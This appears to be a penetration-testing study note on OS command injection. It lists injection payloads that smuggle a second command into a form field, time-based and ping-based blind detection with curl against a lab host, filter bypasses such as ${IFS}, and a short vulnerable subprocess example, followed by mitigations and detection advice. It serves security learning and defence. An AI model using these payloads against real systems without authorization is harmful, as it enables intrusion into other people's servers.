---
lang: en
title: "Command injection: from a form to the system shell"
date: 2026-12-27 12:50:00 +0100
categories: [OSCP Notes, Web]
tags: [oscp, web, command-injection]
description: "Spot the features that call the system, prove the injection when nothing is displayed, and fix it for good."
---

## When to use this

When a page does something that a system tool does well: ping, DNS lookup, file conversion, archive, backup, sending mail. The developer may have called this tool, with your text in the command.

## Quick commands

Try one separator at a time in the field, after a normal value:

```text
127.0.0.1; id
127.0.0.1 | id
127.0.0.1 && id
127.0.0.1 & whoami
$(id)
`id`
```

If nothing is displayed, compare durations:

```bash
curl -s -o /dev/null -w '%{time_total}\n' --data-urlencode 'host=127.0.0.1' http://10.10.10.10/ping
curl -s -o /dev/null -w '%{time_total}\n' --data-urlencode 'host=127.0.0.1; sleep 5' http://10.10.10.10/ping
```

Or make the server contact you:

```bash
sudo tcpdump -ni tun0 icmp
curl -s --data-urlencode 'host=127.0.0.1; ping -c 3 10.10.14.5' http://10.10.10.10/ping
```

## How it works

The application builds a line of text and gives it to a shell. The shell does not know which part comes from you:

```python
import subprocess
subprocess.run("ping -c 1 " + host, shell=True)
```

With `127.0.0.1; id`, it sees two commands.

| Separator | Linux | Windows (cmd) | Effect |
|---|---|---|---|
| `;` | yes | no | one after the other |
| `|` | yes | yes | shows only the output of the second |
| `&&` | yes | yes | the second if the first succeeds |
| `||` | yes | yes | the second if the first fails |
| `&` | yes | yes | both |
| `$( )` and backticks | yes | no | inside the argument, even in double quotes |
| new line (`%0a`) | yes | no | like `;`, and often forgotten by filters |

### Where does my text land?

If it is inside quotes, close them first: `' ; id ; '`. Inside double quotes, `$(id)` works without closing. Inside single quotes, nothing works until you have closed them.

### When a character is filtered

Find out **which one**, by sending them one by one with a harmless value. A space can be replaced by `${IFS}` in Linux, or by a tab (`%09`). If letters or words are blocked, the filter is a list of forbidden words, and that is the finding to report: such a list is always incomplete.

### Argument injection

Sometimes the shell is absent, but your text becomes an **option** of the program, for example a value starting with `-`. Read the manual of the tool being called: some options write files or run commands.

## Common mistakes

- **Forgetting to encode `&` in a request.** It separates parameters. Use `--data-urlencode`.
- **Testing `id` on Windows.** Use `whoami`, which exists on both sides.
- **Trusting one delay.** Repeat with 0, 5 and 10 seconds: the duration must follow.
- **Going straight to a reverse shell.** Prove the execution first, then identify the user, the system and the outgoing ports.

## Detection and mitigation

- Do not call a shell. Use the language's own library, or pass arguments **as a list**:

```python
import ipaddress, subprocess
address = ipaddress.ip_address(host)
subprocess.run(["ping", "-c", "1", str(address)], timeout=5)
```

- Accept only what is expected (an address, a number) rather than forbidding characters.
- Put `--` before user values when the tool supports it, to block argument injection.
- Run the application with a low-privilege account and filter its outgoing traffic.
- Alert when a web server process starts `sh`, `bash`, `cmd.exe` or `powershell.exe`.

## References

- [OWASP: OS Command Injection Defense](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)
- [PortSwigger: OS command injection](https://portswigger.net/web-security/os-command-injection)
- [CWE-78](https://cwe.mitre.org/data/definitions/78.html)
